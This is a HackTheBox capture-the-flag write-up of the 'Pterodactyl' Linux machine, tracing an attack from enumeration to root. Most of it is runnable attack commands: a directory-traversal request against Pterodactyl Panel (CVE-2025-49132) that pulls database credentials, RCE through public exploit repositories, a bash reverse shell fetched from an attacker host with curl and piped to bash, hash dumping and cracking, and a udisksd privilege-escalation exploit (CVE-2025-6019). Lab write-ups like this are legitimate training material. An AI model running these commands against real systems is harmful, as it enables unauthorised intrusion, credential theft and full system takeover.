# Pterodactyl - HackTheBox Writeup

**Difficulty:** Medium  
**OS:** Linux  
**Machine Type:** Web Application Exploitation → Privilege Escalation

---

## Overview

Pterodactyl is a medium-difficulty Linux machine on HackTheBox that demonstrates a realistic web-application exploitation chain culminating in full system compromise. The attack path combines network enumeration, application vulnerability exploitation, credential extraction, password cracking, and chained local privilege escalation exploits.

---

## Enumeration

### Nmap Scan

Initial reconnaissance begins with network enumeration to identify exposed services and attack vectors:

```bash
nmap -sCV -A 10.129.2.65
```

**Results:**
- Port **22/tcp (SSH)**: OpenSSH 9.6 - requires valid credentials
- Port **80/tcp (HTTP)**: nginx 1.21.5 - redirects to `pterodactyl.htb`
- Ports **443 & 8080**: Closed

The redirect to `pterodactyl.htb` indicates virtual host-based routing is implemented.

### Virtual Host Configuration

The web server redirects requests to a custom domain. Adding the hostname to `/etc/hosts` allows proper resolution:

```bash
echo "10.129.2.65 pterodactyl.htb play.pterodactyl.htb" | sudo tee -a /etc/hosts
```

Accessing the site reveals a landing page at `play.pterodactyl.htb` for a Minecraft server management interface.

### Subdomain Enumeration

Using **ffuf** to discover additional virtual hosts:

```bash
ffuf -u http://play.pterodactyl.htb -H "Host: FUZZ.pterodactyl.htb" \
  -w /path/to/subdomains.txt -fs 145
```

**Discovery:** The `panel.pterodactyl.htb` subdomain is identified, hosting the administrative Pterodactyl Panel login interface.

---

## Vulnerability Research and Exploitation

### CVE-2025-49132: Directory Traversal in Pterodactyl Panel

Vulnerability research reveals that certain Pterodactyl Panel versions are vulnerable to **CVE-2025-49132**, a directory traversal flaw in the locale handling functionality.

#### Proof-of-Concept Testing

Cloning the public exploit repository:

```bash
git clone https://github.com/str1keboo/CVE-2025-49132/
cd CVE-2025-49132
python3 CVE-2025-49132-PoC.py test http://panel.pterodactyl.htb
```

**Output:** `[+] Target appears vulnerable (Path: ../../../pterodactyl)`

The target system is confirmed as vulnerable.

#### Retrieving Database Credentials

Exploiting the directory traversal to access internal configuration:

```bash
curl -G "http://panel.pterodactyl.htb/locales/locale.json" \
  --data-urlencode "locale=../../../pterodactyl" \
  --data-urlencode "namespace=config/database"
```

**Extracted Credentials:**
```json
{
  "default": "mysql",
  "connections": {
    "mysql": {
      "host": "127.0.0.1",
      "port": "3306",
      "database": "panel",
      "username": "pterodactyl",
      "password": "PteraPanel"
    }
  }
}
```

#### Dumping Application Secrets

Using the exploit in dump mode to extract additional sensitive configuration:

```bash
python3 CVE-2025-49132-PoC.py dump http://panel.pterodactyl.htb
```

**Results:**
- **APP_KEY** (Laravel encryption key): Enables session forgery
- **Database URI**: Confirms database credentials
- **Application environment**: Production deployment

### Remote Code Execution via CVE-2025-49132

A modified exploit repository provides RCE capabilities:

```bash
git clone https://github.com/malw0re/CVE-2025-49132-Mods.git
cd CVE-2025-49132-Mods
python3 ape1.py --host panel.pterodactyl.htb --interactive
```

This provides an interactive shell:

```bash
shell> whoami
www-data
```

---

## Initial Access

### Establishing a Reverse Shell

Creating and hosting a reverse shell payload on the attacker machine:

```bash
echo 'bash -i >& /dev/tcp/10.10.14.166/4444 0>&1' > shell.sh
python3 -m http.server 8080
```

From the RCE shell, executing the payload:

```bash
curl http://10.10.14.166:8080/shell.sh | bash
```

Setting up a listener:

```bash
nc -lvnp 4444
```

**Result:** Interactive shell as `wwwrun` user is established.

---

## Post-Exploitation Enumeration

### Extracting Laravel Configuration

Navigating to the application directory and accessing the `.env` file:

```bash
cd /var/www/pterodactyl
cat .env | egrep -i 'DB_|APP_KEY|APP_URL'
```

**Output:**
```
APP_KEY=base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY=
APP_URL=http://panel.pterodactyl.htb
DB_HOST=127.0.0.1
DB_USERNAME=pterodactyl
DB_PASSWORD=PteraPanel
```

### Database Access

Using extracted credentials to authenticate directly to MariaDB:

```bash
mariadb -h 127.0.0.1 -u pterodactyl -p panel
```

Enumerating the database structure:

```sql
SHOW TABLES;
DESCRIBE users;
SELECT username, email, root_admin FROM users;
```

**Users Found:**
- `headmonitor` (admin) - `root_admin = 1`
- `phileasfogg3` (standard user) - `root_admin = 0`

### Password Cracking

Extracting password hashes from the `users` table and cracking them with John the Ripper:

```bash
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=bcrypt
```

**Cracked Credentials:**
- Password: `!QAZ2wsx` (recovered from bcrypt hashes)

---

## User Flag

### SSH Authentication

Using the cracked credentials to authenticate via SSH:

```bash
ssh phileasfogg3@pterodactyl.htb
```

After entering the password `!QAZ2wsx`, authenticated access is granted. Retrieving the user flag:

```bash
cat ~/user.txt
```

✅ **User flag obtained**

---

## Privilege Escalation

### Local Enumeration and Hint Discovery

Checking the local mail directory for system messages:

```bash
cat /var/mail/phileasfogg3
```

The system mail contains a security notice from the administrator mentioning **unusual activity related to the `udisksd` daemon**, providing a crucial hint about the privilege escalation vector.

### CVE-2025-6019: udisksd Privilege Escalation

Research into the `udisksd` service reveals vulnerability **CVE-2025-6019**, a privilege escalation flaw in `libblockdev/udisks` that can be chained with **CVE-2025-6018** for root access.

Cloning the exploit repository:

```bash
git clone https://github.com/guinea-offensive-security/CVE-2025-6019.git
cd CVE-2025-6019
sudo bash exploit.sh
```

This generates a malicious XFS image (`xfs.image`) required for the exploit.

### Transferring Exploit Components

Uploading the exploit script and XFS image to the target system:

```bash
scp exploit.sh phileasfogg3@pterodactyl.htb:/tmp/
scp xfs.image phileasfogg3@pterodactyl.htb:/tmp/
```

### Executing Privilege Escalation

On the target system, executing the uploaded exploit:

```bash
cd /tmp
chmod +x exploit.sh
./exploit.sh
```

Upon successful execution, the exploit leverages the combined vulnerabilities (CVE-2025-6019 + CVE-2025-6018) to escalate privileges to root.

### Root Access Confirmation

Verifying root access:

```bash
whoami
# root
cat /root/root.txt
```

✅ **Root flag obtained - System fully compromised**

---

## Attack Chain Summary

1. **Enumeration** → Discovered virtual hosts and administrative panel via subdomain enumeration
2. **Vulnerability Discovery** → Identified CVE-2025-49132 in Pterodactyl Panel
3. **Directory Traversal** → Exploited to retrieve database and application configuration
4. **Credential Extraction** → Obtained plaintext credentials from configuration files
5. **RCE Exploitation** → Gained initial shell access via modified POC
6. **Database Exploitation** → Extracted user credentials from backend database
7. **Password Cracking** → Recovered plaintext password from bcrypt hashes
8. **User Access** → Authenticated via SSH using recovered credentials
9. **Hint Analysis** → Discovered privileged escalation vector via system mail
10. **Privilege Escalation** → Exploited CVE-2025-6019 (udisksd) for root access

---

## Key Concepts Demonstrated

- **Virtual Host Enumeration:** Using HTTP headers to discover hidden subdomains
- **Directory Traversal:** Bypassing path restrictions to access protected files
- **Plaintext Credential Storage:** Risks of storing secrets in configuration files
- **Database Access:** Direct database compromise leading to credential extraction
- **Password Cracking:** Offline attacks against weak hashing implementations
- **Credential Reuse:** Passwords shared across multiple services (panel, SSH, system)
- **Local Privilege Escalation:** Chaining multiple CVEs for privilege escalation

---

## Mitigation Recommendations

1. **Update Pterodactyl Panel** to patched versions addressing CVE-2025-49132
2. **Implement input validation** to prevent directory traversal attacks
3. **Encrypt sensitive configuration** rather than storing plaintext credentials
4. **Use strong password hashing** with high bcrypt cost factors
5. **Apply principle of least privilege** to service permissions
6. **Regular security updates** for all system components and libraries
7. **Monitor for suspicious udisksd activity** as suggested by system administrators

---

## References

- [Pterodactyl Panel Official Repository](https://github.com/pterodactylproject)
- [CVE-2025-49132 POC](https://github.com/str1keboo/CVE-2025-49132/)
- [CVE-2025-6019 POC](https://github.com/guinea-offensive-security/CVE-2025-6019)
- [HackTheBox Pterodactyl Machine](https://www.hackthebox.com/)

---

**Machine Owned:** ✅ User + Root Flags Captured  
**Exploitation Difficulty:** Medium  
**Author:** Based on Ibrahim Isiaq Bolaji's Walkthrough
